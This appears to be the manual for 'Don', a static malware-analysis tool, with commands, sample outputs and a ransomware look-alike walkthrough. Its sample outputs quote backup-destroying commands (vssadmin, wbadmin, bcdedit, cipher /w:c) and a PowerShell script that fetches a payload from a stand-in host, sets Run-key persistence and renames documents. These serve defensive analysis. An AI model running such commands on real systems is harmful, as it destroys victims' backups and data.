md5       : cbebaecdbfaa5b810f3073e56c5daa03
sha256    : 6d84e9a0cd6255e91e8cd413f03b84376d2d6e3ad98128443d33bd76b03d5a1a
compiler  : MSVC / Visual Studio (C or C++) [high confidence]
structure : normal (score 0)
rules     : low (10/100)
signature : unsigned
built     : 2022-08-06 06:41:05 UTC - plausible (can still be forged)
entry     : 0x427c in section '.text'
version   : company: Simple Launcher User | product: Simple Launcher | original name: t64.exe
imports   : 86 functions, 0 exports, TLS callbacks: no
api groups: anti-debug, dynamic resolution, execution (4 risky imports)
indicators: 1 IP (see: ioc)
top reasons:
  [behavior/medium] debugger detection
  [behavior/low] timing checks
  [rule/info] dynamic_api_resolution
next steps:
  don t64.exe behavior
  don t64.exe packers
  don t64.exe mitre
  don t64.exe net
  don t64.exe case --out DIR
static analysis only: the file was never run.

```

#### `why`

Explain every number behind the verdicts (rules, API score, packing, type guess) so a false positive can be judged.

Usage: `don <FILE> why [OPTIONS]`

Example:

```text
$ don lookalike-locker.exe why
Why Don says what it says about lookalike-locker.exe
sha256 13e16702d484d4126f12ff122217fe4edb4b138df0e8e78932d2faab7f6d8ca1

Known-good: not marked. To mark it: don FILE known-good --add --note "why"

Rules verdict: high (100/100): sum of the weights of matched rules
  +55  process_injection_chain (high)
      classic remote-process injection trio imported together
  +25  persistence_run_key (warn)
      writes to a Run registry key (survives reboot)
      matched: run
  +25  ransomware_language (warn)
      ransom-note phrasing (also appears in jokes/docs - manual review needed)
      matched: r1
  +10  BASE64_table (info)
      Look for Base64 table
      matched: c0
  +10  Chacha_256_constant (info)
      Look for 256-bit key Chacha stream cipher constant
      matched: c0
      matched: split1
      matched: split2
  to stop one rule firing on your files: don FILE known-good --ignore-rule RULE_NAME

API capability score: 33/100 (high): capability present in the imports, not proof of use
  +25  process injection
  +8  registry

Packing verdict: normal (score 1)
  +1: very few imports (5)

Type guess (heuristic):
  ransomware-like: AES only (symmetric; key held or derived on the machine), appends .wncry, drops a ransom note, sabotages recovery [high]
      - string: your files have been encrypted. send 0.05 btc to 1preparedteachingaddressonly to
      - string: vssadmin delete shadows /all /quiet
      - string: .wncry
  process injector / loader-like [high]
      - imports writeprocessmemory
      - imports createremotethread
      - imports virtualallocex

Reading this: every line above is a reason, none is a behavior proof. If these are all things your own program legitimately does, mark it known-good; the findings stay visible.

```

#### `ransom`

Ransomware variant report: extension, note, crypto scheme, recovery sabotage, targets, payment - each with evidence.

Usage: `don <FILE> ransom [OPTIONS]`

Example:

```text
$ don lookalike-locker.exe ransom
Ransomware variant report (HEURISTIC - static evidence, not a verdict)

Variant: AES only (symmetric; key held or derived on the machine), appends .wncry, drops a ransom note, sabotages recovery

Appended extension(s):
  - .wncry
      evidence: string: .wncry

Ransom note:
  - ransom note text
      evidence: string: your files have been encrypted. send 0.05 btc to 1preparedteachingaddressonly to get them back.

Crypto scheme:
  - AES only (symmetric; key held or derived on the machine)
      evidence: AES S-box constants

Recovery sabotage:
  - deletes volume shadow copies (backup sabotage)
      evidence: string: vssadmin delete shadows /all /quiet
  - deletes shadow copies via WMI
      evidence: string: wmic shadowcopy delete
  - disables recovery options via bcdedit
      evidence: string: bcdedit /set {default} recoveryenabled no
  - disables automatic recovery
      evidence: string: bcdedit /set {default} recoveryenabled no
  - deletes the backup catalog
      evidence: string: wbadmin delete catalog -quiet
  - wipes free space after deletion
      evidence: string: cipher /w:c

Targets:
  - document/data file types (.txt)
      evidence: file-type strings present


```

#### `diff`

Diff against another PE file (imports/exports/sections/IOCs/toolchain/verdict).

Usage: `don <FILE> diff [OPTIONS] <OTHER>`

Options specific to this command:

```text
  <OTHER>  
```

Example:

```text
$ don t64.exe diff t64-upx.exe
A: t64.exe (108032 bytes)
B: t64-upx.exe (62464 bytes)
timestamp: 2022-08-06 06:41:05 UTC -> 2022-08-06 06:41:05 UTC (forgeable)
verdict: normal (0) -> likely packed (16)
sections:
  + UPX0
  + UPX1
  - .data
  - .pdata
  - .rdata
  - .reloc
  - .text
sections with changed bytes (same name, different SHA-256):
  ~ .rsrc
imports:
  + kernel32.dll!LoadLibraryA
  + kernel32.dll!VirtualProtect
  - kernel32.dll!AssignProcessToJobObject
  - kernel32.dll!CloseHandle
  - kernel32.dll!CompareStringW
  - kernel32.dll!CreateFileW
  - kernel32.dll!CreateJobObjectA
  - kernel32.dll!CreateProcessW
  - kernel32.dll!DecodePointer
  - kernel32.dll!DeleteCriticalSection
  - kernel32.dll!EncodePointer
  - kernel32.dll!EnterCriticalSection
  - kernel32.dll!FlsAlloc
  - kernel32.dll!FlsFree
  - kernel32.dll!FlsGetValue
  - kernel32.dll!FlsSetValue
  - kernel32.dll!FlushFileBuffers
  - kernel32.dll!FormatMessageW
  - kernel32.dll!FreeEnvironmentStringsW
  - kernel32.dll!GetACP
  - kernel32.dll!GetCPInfo
  - kernel32.dll!GetCommandLineA
  - kernel32.dll!GetCommandLineW
  - kernel32.dll!GetConsoleCP
  - kernel32.dll!GetConsoleMode
  - kernel32.dll!GetCurrentProcess
  - kernel32.dll!GetCurrentProcessId
  - kernel32.dll!GetCurrentThreadId
  - kernel32.dll!GetEnvironmentStringsW
  - kernel32.dll!GetExitCodeProcess
... (56 more lines)
```

#### `similar`

Fuzzy-hash similarity (ssdeep-style) between the file and another file.

Usage: `don <FILE> similar [OPTIONS] <OTHER>`

Options specific to this command:

```text
  <OTHER>  The other file to compare against
```

Example:

```text
$ don t64.exe similar t64-upx.exe
ssdeep  t64.exe  3072:j8wDSRUT0kbAYn2GgYleYN2fHYTo+N:j8DRUTBbAMpgYUgT9
ssdeep  t64-upx.exe  1536:7bzt2TrMPJNwiUbbDt/w1jwQEQ/+cK2fHYT0yM:7bpArggiUbC1jDB/ZfHYT0yM
similarity: 71/100  (likely same family)

```

#### `known-good`

Known-good list for false positives: --add/--remove this exact file (sha256), --ignore-rule/--unignore-rule NAME, --list. Findings stay visible.

Usage: `don <FILE> known-good [OPTIONS]`

Options specific to this command:

```text
      --add                            
      --json                           Print JSON instead of text
      --mode <MODE>                    Analysis mode: static (default), dynamic or both. dynamic/both upload the file to YOUR OWN CAPE server (configured in the Settings tab / don.conf) and need --yes to confirm the upload. Applies to `report` and `dynamic`. Don itself never runs the file [possible values: static, dynamic, both]
      --remove                         
      --list                           
      --yes                            Confirm that the sample may be uploaded to the configured CAPE server
      --csv                            With a folder and `triage`: print the batch result as CSV (file,type,verdict,score,sha256)
      --note <NOTE>                    
      --ignore-rule <IGNORE_RULE>      
  -r, --recursive                      With a folder and `triage`: also walk sub-folders (depth 8, at most 5000 files)
      --explain                        With `triage`: add a plain-language "meaning" line under each known reason
      --unignore-rule <UNIGNORE_RULE>  
      --export-list <EXPORT_LIST>      Save the whole list to this file (backup / move to another machine)
      --min-score <MIN_SCORE>          With a folder and `triage`: only show files whose score is at least N
      --import-list <IMPORT_LIST>      Merge entries from a list file made by --export-list (existing entries win)
      --markdown                       With `triage`: print the result as a Markdown report (single file or folder)
  -h, --help                           Print help
```

Example:

```text
$ don t64.exe known-good --list
known-good list: ~/.config/don/known_good.txt
this file: not marked
```

### 14.6 Other file types

#### `archive`

Scan a whole ZIP archive: every file inside extracted in memory and statically scanned (nothing executed).

Usage: `don <FILE> archive [OPTIONS]`

Example:

```text
$ don archive-mixed.zip archive
ARCHIVE SCAN: archive-mixed.zip (extracted and scanned in memory only - nothing executed, nothing written to disk)
entries   : 5 scanned
overall   : HIGH (heuristic score 72/100, capability not proof) (worst verdict found inside)
findings:
  ! setup.jar: extension mismatch: the name says .jar but the CONTENT is Windows PE executable (x86-64 (AMD64)) - this file was renamed, most likely to hide what it really is
  ! run.vbs: HIGH (heuristic score 72/100, capability not proof)
  ! nested.zip!notes.txt: extension mismatch: the name says .txt but the CONTENT is script / text (PowerShell (probable)) - this file was renamed, most likely to hide what it really is
  ! nested.zip!notes.txt: SUSPICIOUS (heuristic score 44/100, capability not proof)
  ! ../evil.dat: zip-slip style path
  ! ../evil.dat: extension mismatch: the name says .dat but the CONTENT is script / text (batch / cmd) - this file was renamed, most likely to hide what it really is
  ! ../evil.dat: SUSPICIOUS (heuristic score 45/100, capability not proof)
readme.txt                                                 13  script / text (plain text)   CLEAN-LOOKING (heuristic score 0/100, capability not proof)
setup.jar                                              108032  Windows PE executable (x86-6 low (10/100)
  ! extension mismatch: the name says .jar but the CONTENT is Windows PE executable (x86-64 (AMD64)) - this file was renamed, most likely to hide what it really is
run.vbs                                                   226  script / text (VBScript (pro HIGH (heuristic score 72/100, capability not proof)
nested.zip                                                425  ZIP archive                  CLEAN-LOOKING (heuristic score 0/100, capability not proof)
  nested.zip!notes.txt                                      397  script / text (PowerShell (p SUSPICIOUS (heuristic score 44/100, capability not proof)
    ! extension mismatch: the name says .txt but the CONTENT is script / text (PowerShell (probable)) - this file was renamed, most likely to hide what it really is
../evil.dat                                               166  script / text (batch / cmd)  SUSPICIOUS (heuristic score 45/100, capability not proof)
  ! zip-slip style path (never written anywhere: extraction is in memory only)
  ! extension mismatch: the name says .dat but the CONTENT is script / text (batch / cmd) - this file was renamed, most likely to hide what it really is

static analysis only: the archive and everything in it was never run.

```

#### `asar`

Electron asar archive: list files, or extract with --extract DIR (static, nothing executed).

Usage: `don <FILE> asar [OPTIONS]`

Options specific to this command:

```text
      --extract <EXTRACT>      Extract every file to this directory
```

Example:

```text
$ don app.asar asar
Electron asar archive: 4 files
         51  main.js
         21  native.node (executable)
         36  package.json
         20  sub/renderer.js
--extract DIR to unpack; scan extracted .js files with `don FILE` (script scan)

```

#### `py`

Python: PyInstaller archive listing + .pyc/marshal bytecode to pseudo-source. Static only. --raw for the opcode listing.

Usage: `don <FILE> py [OPTIONS]`

Options specific to this command:

```text
      --raw                    
```

Example:

```text
$ don py-sample.pyc py
Python 3.10 bytecode file

[finding] subprocess : starts processes (ATT&CK T1059)
[finding] socket : network sockets (ATT&CK T1095)
[finding] b64decode : base64 decode (ATT&CK T1140)
[finding] exec : dynamic code execution (ATT&CK T1059.006)
[finding] Popen : starts processes (ATT&CK T1059)

def <module>()  # /tmp/sample_py.py line 1
    import base64
    import subprocess
    import socket
    payload = base64.b64decode("cHJpbnQoMSk=")
    exec(payload)
    def run  # see below (run)
    s = socket.socket()
    return None

def run(cmd)  # /tmp/sample_py.py line 4
    return subprocess.Popen(cmd, True  /*kw ("shell")*/)

```

#### `elf`

ELF: dependencies, RPATH checks, symbols, section entropy.

Usage: `don <FILE> elf [OPTIONS]`

Example:

```text
$ don t-elf elf
ELF ELF64, DYN (shared object / PIE), x86-64, entry 0x1060
interpreter: /lib64/ld-linux-x86-64.so.2
stripped: no
entry in: .text
needed (1): libc.so.6
runpath: $ORIGIN/lib
sections (31):
  .interp              0x318 28 bytes entropy 3.94
  .note.gnu.property   0x338 48 bytes entropy 0.00
  .note.gnu.build-id   0x368 36 bytes entropy 0.00
  .note.ABI-tag        0x38c 32 bytes entropy 0.00
  .gnu.hash            0x3b0 36 bytes entropy 0.00
  .dynsym              0x3d8 168 bytes entropy 0.00
  .dynstr              0x480 155 bytes entropy 0.00
  .gnu.version         0x51c 14 bytes entropy 0.00
  .gnu.version_r       0x530 48 bytes entropy 0.00
  .rela.dyn            0x560 192 bytes entropy 0.00
  .rela.plt            0x620 24 bytes entropy 0.00
  .init                0x1000 27 bytes entropy 4.24
  .plt                 0x1020 32 bytes entropy 3.56
  .plt.got             0x1040 16 bytes entropy 3.38
  .plt.sec             0x1050 16 bytes entropy 3.38
  .text                0x1060 289 bytes entropy 5.19
  .fini                0x1184 13 bytes entropy 3.24
  .rodata              0x2000 9 bytes entropy 2.64
  .eh_frame_hdr        0x200c 68 bytes entropy 3.29
  .eh_frame            0x2050 236 bytes entropy 3.64
  .init_array          0x3da8 8 bytes entropy 0.00
  .fini_array          0x3db0 8 bytes entropy 0.00
  .dynamic             0x3db8 512 bytes entropy 0.00
  .got                 0x3fb8 72 bytes entropy 0.42
  .data                0x4000 16 bytes entropy 0.67
  .bss                 0x4010 8 bytes entropy 0.00
  .comment             0x0 45 bytes entropy 4.01
  .symtab              0x0 912 bytes entropy 0.00
  .strtab              0x0 501 bytes entropy 0.00
  .shstrtab            0x0 282 bytes entropy 0.00
imported symbols (6): __libc_start_main, _ITM_deregisterTMCloneTable, system, __gmon_start__, _ITM_registerTMCloneTable, __cxa_finalize
exported symbols (0): 
[medium] $ORIGIN in RPATH/RUNPATH ($ORIGIN/lib) - libraries load relative to the executable; hijackable if its directory is writable

```

#### `decompile`

Java bytecode to pseudo-source (class or jar). Static only. --raw for the instruction listing.

Usage: `don <FILE> decompile [OPTIONS]`

Options specific to this command:

```text
      --raw                    
```

Example:

```text
$ don java-suspicious.jar decompile
class a.iiiii extends java.lang.Object {
  void iiiii() {
    // no code (abstract/native)
  }
  void IIIII() {
    // no code (abstract/native)
  }
  void lllll() {
    // no code (abstract/native)
  }
  void IlIlI() {
    // no code (abstract/native)
  }
  void iIiIi() {
    // no code (abstract/native)
  }
  void lIlIl() {
    // no code (abstract/native)
  }
  void OOOOO() {
    // no code (abstract/native)
  }
  void O0O0O() {
    // no code (abstract/native)
  }
  void loadn() {
    // no code (abstract/native)
  }
}

class a.Dec extends java.lang.Object {
  static String z(String v0) {
      return (? ^ v0);
  }
}

class a.IIIII extends java.lang.Object {
  void O0O0O() {
    // no code (abstract/native)
  }
  void OOOOO() {
    // no code (abstract/native)
  }
  void lIlIl() {
    // no code (abstract/native)
... (19 more lines)
```

#### `deobf`

Script: peel obfuscation layer by layer and print the readable text of each layer (static, nothing runs).

Usage: `don <FILE> deobf [OPTIONS]`

Example:

```text
$ don lookalike-dl.ps1 deobf
===== layer 0 : original file (397 chars) =====
$u = "hxxp://updates.example.com/payload.bin"
$p = "$env:TEMP\update.bin"
Invoke-WebRequest -Uri $u -OutFile $p
Set-ItemProperty -Path "HKCU:\Software\Microsoft\Windows\CurrentVersion\Run" -Name Updater -Value $p
$b = [Convert]::FromBase64String("SGVsbG8gdGVhY2hpbmcgc2FtcGxl")
Get-ChildItem C:\Users -Recurse -Include *.docx | ForEach-Object { Rename-Item $_.FullName ($_.FullName + ".locked") }


===== layer 1 : base64 text decoded (21 chars) =====
Hello teaching sample


```

### 14.7 Reports and folders

#### `report`

Full self-contained report: --html out.html and/or --md out.md.

Usage: `don <FILE> report [OPTIONS]`

Options specific to this command:

```text
      --html <HTML>                  
      --json                         Print JSON instead of text
      --md <MD>                      
      --mode <MODE>                  Analysis mode: static (default), dynamic or both. dynamic/both upload the file to YOUR OWN CAPE server (configured in the Settings tab / don.conf) and need --yes to confirm the upload. Applies to `report` and `dynamic`. Don itself never runs the file [possible values: static, dynamic, both]
      --json-file <JSON_FILE>        compact machine-readable JSON report
      --yes                          Confirm that the sample may be uploaded to the configured CAPE server
      --csv                          With a folder and `triage`: print the batch result as CSV (file,type,verdict,score,sha256)
      --vm-artifacts <VM_ARTIFACTS>  also correlate artifacts exported from YOUR isolated VM run and fold them into the report + verdict
  -r, --recursive                    With a folder and `triage`: also walk sub-folders (depth 8, at most 5000 files)
      --vt                           also add a VirusTotal hash lookup (sends only the sha256; needs your saved API key)
      --explain                      With `triage`: add a plain-language "meaning" line under each known reason
      --min-score <MIN_SCORE>        With a folder and `triage`: only show files whose score is at least N
      --markdown                     With `triage`: print the result as a Markdown report (single file or folder)
  -h, --help                         Print help
```

#### `case`

Write a case folder (IOC json, STIX, YARA, summary, recovered source/layers). The sample is not copied.

Usage: `don <FILE> case [OPTIONS] --out <OUT>`

Options specific to this command:

```text
      --out <OUT>              
```

#### `batch`

Batch: analyze every PE in a directory (pass the directory as <file>), one JSON summary per file + index.

Usage: `don <FILE> batch [OPTIONS]`

Options specific to this command:

```text
      --html-file <HTML_FILE>  also write an HTML table report here
      --baseline <BASELINE>    earlier batch output (JSON lines saved from stdout); marks files as new / changed / unchanged by SHA-256 and lists removed ones
```

Example:

```text
$ don corpus batch
{"capability_score":90,"file":"corpus/a.js","md5":"1227cfaacb64facc8580e855e854e86c","packers":[],"payloads":6,"sha256":"99958010c1bdbdbf66132337fd210860cf4600801005
{"capability_score":44,"file":"corpus/dl.ps1","md5":"4fe2057ff4f6b221782b62be50f7c8e5","packers":[],"payloads":7,"sha256":"e9450c3db8079659438ac512b1955d1ed6e611ca44
{"capability_score":15,"digest_matches":null,"domains":0,"file":"corpus/go32-hello-upx.exe","imports":4,"ips":0,"md5":"a5d400fea1bc52ec9f51492ae343c686","packers":["
{"capability_score":5,"digest_matches":null,"domains":3,"file":"corpus/go32-hello.exe","imports":45,"ips":0,"md5":"6dba810fb8f86536cebb6c89c143d63c","packers":["Go",
{"capability_score":15,"digest_matches":null,"domains":0,"file":"corpus/go64-hello-upx-lzma.exe","imports":4,"ips":0,"md5":"0d4d68e5fd3ccc686a072ca77de02d13","packer
{"capability_score":15,"digest_matches":null,"domains":0,"file":"corpus/go64-hello-upx.exe","imports":4,"ips":0,"md5":"044a74d86b5d4c5f13a76d65d4d5b2ad","packers":["
```

Each line is one file. `packers` is the plain list of names; `packer_hits` carries the same hits with their `kind` and `confidence` (`high`, `medium` or `low`), so a low-confidence guess is not read as a confirmed one.

### 14.8 Needs setup (your own server, VM or account)

#### `dynamic`

Run the file on YOUR OWN CAPE server (upload, poll, fetch report). Needs --yes. Never runs it locally.

Usage: `don <FILE> dynamic [OPTIONS]`

Options specific to this command:

```text
      --server <SERVER>        server URL (default: cape_url from the config file)
      --token <TOKEN>          API token (default: DON_CAPE_TOKEN env var or cape_token from the config file)
      --machine <MACHINE>      analysis VM name (optional)
      --max-wait <MAX_WAIT>    give up after this many seconds [default: 1800]
      --task <TASK>            collect an ALREADY-SUBMITTED task id instead of uploading again (no upload, no --yes needed)
      --shots <SHOTS>          save the guest VM's screenshots (PNG) into this folder
      --json-file <JSON_FILE>  write the summarized dynamic result as JSON to this file
```

#### `vm-handoff`

Package the file for YOUR OWN isolated offline VM (checklist + sha256 manifest). Don never touches a VM.

Usage: `don <FILE> vm-handoff [OPTIONS]`

Options specific to this command:

```text
      --i-have-an-isolated-offline-vm  required every time: confirms the VM is isolated and its network is OFF
      --json                           Print JSON instead of text
      --mode <MODE>                    Analysis mode: static (default), dynamic or both. dynamic/both upload the file to YOUR OWN CAPE server (configured in the Settings tab / don.conf) and need --yes to confirm the upload. Applies to `report` and `dynamic`. Don itself never runs the file [possible values: static, dynamic, both]
      --out <OUT>                      folder to write the hand-off package into (default: next to the file)
      --yes                            Confirm that the sample may be uploaded to the configured CAPE server
      --csv                            With a folder and `triage`: print the batch result as CSV (file,type,verdict,score,sha256)
  -r, --recursive                      With a folder and `triage`: also walk sub-folders (depth 8, at most 5000 files)
      --explain                        With `triage`: add a plain-language "meaning" line under each known reason
      --min-score <MIN_SCORE>          With a folder and `triage`: only show files whose score is at least N
      --markdown                       With `triage`: print the result as a Markdown report (single file or folder)
  -h, --help                           Print help
```

#### `vm-correlate`

Correlate VM-run artifacts (ProcMon CSV / Regshot / dropped files) with the static analysis. Read-only.

Usage: `don <FILE> vm-correlate [OPTIONS] --artifacts <ARTIFACTS>`

Options specific to this command:

```text
      --artifacts <ARTIFACTS>  folder with artifacts exported from YOUR isolated VM run
```

#### `vt`

VirusTotal: hash lookup (sends only the sha256). --relations adds contacted domains/IPs/dropped files. --upload sends the FILE (needs --yes). --set-key reads the API key from stdin; --forget-key deletes it.

Usage: `don <FILE> vt [OPTIONS]`

Options specific to this command:

```text
      --relations              
      --upload                 
      --set-key                
      --forget-key             
```

#### `ai-summary`

AI summary of the static analysis: sends the report text to YOUR chosen LLM provider (OpenRouter / OpenAI-compatible / Anthropic / Gemini). Key stored locally only; the configured model is used exactly as written, never a paid fallback.

Usage: `don <FILE> ai-summary [OPTIONS] --provider <PROVIDER> --model <MODEL>`

Options specific to this command:

```text
      --provider <PROVIDER>    openrouter | openai | anthropic | gemini
      --model <MODEL>          exact model id, e.g. nvidia/nemotron-3-ultra-550b-a55b:free - used verbatim
      --base <BASE>            endpoint URL (only needed for an OpenAI-compatible provider)
      --set-key                read the API key from stdin and store it locally for this provider
      --forget-key             delete this provider's locally stored key
```

#### `live`

LIVE: network connections of running processes (does not run the file).

Usage: `don <FILE> live [OPTIONS]`

## 15. Optional integrations (need your own setup)

None of these run unless you set them up, and none of them run the file on your computer.

| Feature | What it needs | What is sent | What the tab shows |
|---|---|---|---|
| `vt` / VirusTotal tab | Your own VirusTotal API key | SHA-256 hash only. The file only with `--upload --yes` (or the separate GUI button) | Shown as setup screen |
| `dynamic` / Dynamic tab | Your own CAPE server and token (`--server`, `--token` or `DON_CAPE_TOKEN`, or the config file) | The file, only to your server, only with `--yes`; `--task <id>` collects a report and sends nothing | Help screen only, not tested against a real server |
| `vm-handoff` / VM hand-off tab | Your own isolated, offline virtual machine. `--i-have-an-isolated-offline-vm` is required every time | Nothing. Writes a checklist and manifest package (`--out`) | Help screen only, not tested against a real machine |
| `vm-correlate` / `vm-correlate` view | A folder of artifacts exported from your VM run (`--artifacts`) | Nothing. Read-only | Help screen only |
| `ai-summary` / AI summary in Settings | Your own provider key and model id | The finished report text, to the provider you choose | Setup screen, key masked |
| `live` / Live tab | Nothing | Nothing. Lists connections of processes on your own computer | Rows hidden for privacy |



## 16. Worked example: a ransomware-like look-alike

> **Safety note:** the file used here is **not real malware**. It is a 1.8 KB test file built for teaching. It contains the same *kinds* of strings and imports a ransomware sample would have (a run key, shadow-copy commands, an AES table, a ransom-note sentence, a fake payment address, process-injection APIs) but it does nothing. Don only reads it. No real ransomware sample is used anywhere in this material.

What Don shows for it:

1. **Top bar:** `rules: high 100/100`. Don flags the file from what is inside, not from a name or signature.
2. **Summary:** the behaviors and the top MITRE techniques that match (for example `T1055 Process Injection`, `T1547.001 Boot or Logon Autostart Execution`), plus a few imports in the API card (`VirtualAllocEx`, `CreateRemoteThread`, `WriteProcessMemory`).
3. **Data > Rules:** verdict `high`, with matches such as `process_injection_chain`, `persistence_run_key` and `ransomware_language`, and the evidence strings that triggered each rule. Every finding points back to the evidence so you can judge it yourself.
4. **Views > ransom:** the report lists the extension that would be added to files (`.wncry`, as an evidence string), the ransom-note text, the crypto scheme (an AES S-box, "AES only (symmetric; key held or derived on the machine)") and the recovery sabotage steps: deleting volume shadow copies, deleting shadow copies through WMI, disabling recovery options with `bcdedit`, disabling automatic recovery, deleting the backup catalog, and wiping free space.
5. **Triage:** a combined verdict with the top reasons, file type, signature state and indicators in one panel.
6. **Scripts:** a harmless PowerShell look-alike download script is read layer by layer with `deobf`: the original text, a base64 layer with its decoded preview, the web request and the run-key persistence it would use. The link in it is a reserved fake address. The script is never run.

Real ransomware is more complex, and Don does not claim to catch everything. In a few seconds it gives a clear, explainable picture of what a file is *built to do*, with evidence.



## 17. Other file types

Don decides the type from the content and says when the name disagrees (for example a `.jar` that is really a Windows executable). When Don does not support a type, it tells you so.

| Type | How Don handles it | Typical commands |
|---|---|---|
| Windows PE (`.exe`, `.dll`, `.sys`) | Full analysis: headers, sections, imports, exports, resources, compiler, packers, code, pseudo-C, rules, emulator | everything in section 14 |
| Java JAR / class | Reads classes and entries in memory, scores them, and reports findings such as a class file with the wrong extension, an embedded Windows executable, look-alike name mangling, runtime class loading, string encryption, a hard-coded web hook URL, process execution. `decompile` gives approximate pseudo source (`--raw` for the instruction listing) | `triage`, `info`, `decompile`, `ioc` |
| ZIP archive | `archive` scans every entry in memory and reports type and score per entry, extension mismatches and zip-slip style paths | `archive` |
| PowerShell, JavaScript, VBScript, batch | Reads as text, peels encoding layers (base64, URL-escape) and reports download calls, hidden windows, execution-policy bypass and run keys, mapped to ATT&CK techniques | `triage`, `deobf` |
| Python bytecode / PyInstaller | `.pyc` to pseudo source with findings such as `subprocess`, `socket`, `exec` and their ATT&CK ids | `py`, `py --raw` |
| Electron `asar` | Lists files and marks executables (for example a `.node` module); `--extract DIR` unpacks | `asar` |
| Linux ELF | Triage page, dependencies, interpreter, run path, sections with entropy | `triage`, `elf` |
| Android APK | Permissions (for example reading and sending SMS), program calls that load extra code, embedded payloads, URLs | `triage` |
| Office documents (`.docm`, `.rtf`) | Auto-run macros, macros that start PowerShell, remote template links, old Equation Editor objects. A static text scan: nothing is opened or run | `triage` |
| NSIS / Inno installers | Recognized from text and structure; the installer name is shown by Compiler | `compiler`, `triage` |
| .NET | Metadata overview and CIL listing commands exist (`dotnet`, `il`). There is no .NET sample in the fixtures, so these are documented without a worked example | `dotnet`, `il` |





## 18. Which programming languages can Don analyze?

Don reads **finished programs**, not source code. What matters is the kind of file the language produces.

| Language / toolchain | Output | Support |
|---|---|---|
| C and C++ (Microsoft Visual C++) for Windows | PE | **Deepest.** Rich header and linker version identify the toolchain; every tab and command works |
| Go for Windows | PE | Recognized from strings every Go program carries (build id, runtime names, the pclntab header). Large because it carries its own runtime and imports little. UPX-packed Go files show the packer and can be unpacked (including UPX with the LZMA method) |
| Installers (NSIS and look-alikes), drivers (`.sys`), libraries (`.dll`) | PE | Analyzed like any PE file: imports, exports, sections, verdict. Compiler or installer shown when there is evidence |
| C++ and Rust for Linux | ELF | ELF report and triage verdict: dependencies (for example the standard C++ library), interpreter, run path, sections and entropy. PE-only commands such as imports by capability or the Rich header report a clear error instead |
| Rust or Linux-style C++ for Windows | PE | **Not tested.** No verdict is claimed |
| Java | JAR / class | See section 17 |
| Python | `.pyc` / PyInstaller | See section 17 |

The rule is simple: Windows programs get the full analysis whatever the language, Go and UPX-packed files are recognized, and Linux files get the ELF report.



## 19. Concepts, glossary and FAQ

### 19.1 How scores work

- **rules score** (`rules: low 10/100`): the detection rules matched, with weights. Verdict words are `low`, `medium`, `high`.
- **API capability score** (`ELEVATED 23/100`): how much risky-API capability was found in the imports.
- **Packing verdict / structure score** (`NORMAL 0/100`): structural signs of packing.
- **static scan score**: the single score shown for non-PE files (scripts, JAR, documents).
- **Triage verdict**: a combined heuristic such as `CLEAN-LOOKING`, `SUSPICIOUS` or `HIGH`, always followed by *capability not proof*.

### 19.2 Glossary

| Term | Meaning |
|---|---|
| PE | Portable Executable, the Windows program format |
| ELF | Executable and Linkable Format, the Linux program format |
| Entropy | How random bytes look, 0 to 8. High means compressed or encrypted |
| Imphash | A hash of the import table, useful to group related files |
| ssdeep | A fuzzy hash that scores similarity between two files |
| Rich header | Build-tool information the Microsoft linker leaves in the file |
| Overlay | Data appended after the last section |
| TLS callback | Code that runs before the entry point |
| IOC | Indicator of compromise: a hash, URL, domain, IP address, mutex, path |
| STIX | A standard format for sharing indicators between tools |
| YARA | A rule language for matching patterns in files |
| MITRE ATT&CK | A public table of attacker techniques; Don maps capabilities to it |
| UPX | A common open-source executable packer |
| Packer / protector | A tool that compresses or protects a program to make it harder to read |
| CAPE | A sandbox you can host yourself |
| Emulation | Interpreting instructions inside Don instead of running them on the CPU |

### 19.3 Frequently asked questions

**Does Don run my file?** No. Not for analysis, not for unpacking, not for emulation.

**Is a low score a proof of safety?** No. A miss is not proof of safety. Don says this in its profile output.

**Can I trust the compile date?** Not by itself. Compile timestamps can be forged or zeroed.

**Why does the packed file say "structurally valid" and not "safe"?** Because the check only means the headers parse. Whether the program is safe is a different question that static parsing cannot answer.

**Does the window do anything the terminal cannot?** No. They share one engine and print the same output.

**Which build is the window?** A native egui application, not a web view and not Tauri.

**Where are my keys stored?** Only the keys you type in Settings, as plain text next to the config file, never synced or exported. Don never prints a saved key back in full.

### 19.4 Known limits

- Pseudo-C, Java and Python pseudo source are approximate and not the original code.
- The emulator covers part of the code and stops on unsupported instructions.
- Commercial protectors are detected, not unpacked. What the work on a virtualized entry does give you is a decrypted image and an entry stated as virtualized, never a runnable file; section 6.5c says what it claims and what it refuses to claim.
- Dynamic (CAPE), VM hand-off and VM correlate need your own infrastructure and were not tested against a real server or machine.
- Rust or Linux-style C++ programs built for Windows were not tested.
- Real malware can defeat static analysis. Use Don first, then an isolated environment for anything deeper.

## 20. Research references

The unpacker was designed after reading published unpacking tools. None of their code is in this repository; where one of their methods shaped ours, it is named here.

- **ck0i/Demida** (MIT): the entry-point boundary. Take the ranges the original code should occupy as the target, treat the first transfer of control into them as the line between the stub and the payload it started, and rebuild the image and its data directories from the mapped result instead of trusting the packed headers. Demida reaches that boundary by driving the target under a debugger; Don reaches it inside its own interpreter, where nothing runs natively.
- **notsnakesilent/VMPStatic** (MIT): the static side of VMProtect. Recognising its sections and stubs, and rebuilding a decompressed image from the file alone, with no execution.
- **x86rc/unthemidator** (no license file published): the outline of universal Themida handling - a full PE rebuild, import decryption, entry-point location and protector version identification, all without running the target.

## Appendix A. Complete help text

Verbatim output of `don --help` and of `--help` for every command.

### A.0 `don --help`

```text
Static PE analyzer. Never executes the file.

Usage: don [OPTIONS] <FILE> [COMMAND]

Commands:
  info            Everything except disassembly/pseudo-C (default)
  archive         Scan a whole ZIP archive: every file inside extracted in memory and statically scanned (nothing executed)
  asar            Electron asar archive: list files, or extract with --extract DIR (static, nothing executed)
  headers         File header, optional header, flags
  sections        Sections with entropy and flags
  imports         Imported functions grouped by DLL (includes delay-load imports)
  exports         Exported functions
  pdb             PDB path / GUID / age from the debug directory
  resources       Resources: tree, version info, manifest
  tls             TLS callbacks (code that runs BEFORE the entry point)
  relocs          Base relocation table summary
  cert            Authenticode certificates + signed-digest check (chain/RSA signature/timestamp NOT verified)
  dynamic         Run the file on YOUR OWN CAPE server (upload, poll, fetch report). Needs --yes. Never runs it locally
  ioc             IOC export: JSON (default) or --stix for a STIX 2.1 bundle. Works on PE, Java, script and unknown files
  yara            Generate a YARA rule from the file's static strings (review before use)
  triage          One-screen triage: type, verdict, top reasons, next commands. Works on any file type
  case            Write a case folder (IOC json, STIX, YARA, summary, recovered source/layers). The sample is not copied
  il              .NET: CIL method bodies as instruction list (--raw) or approximate pseudo-C#. Static only
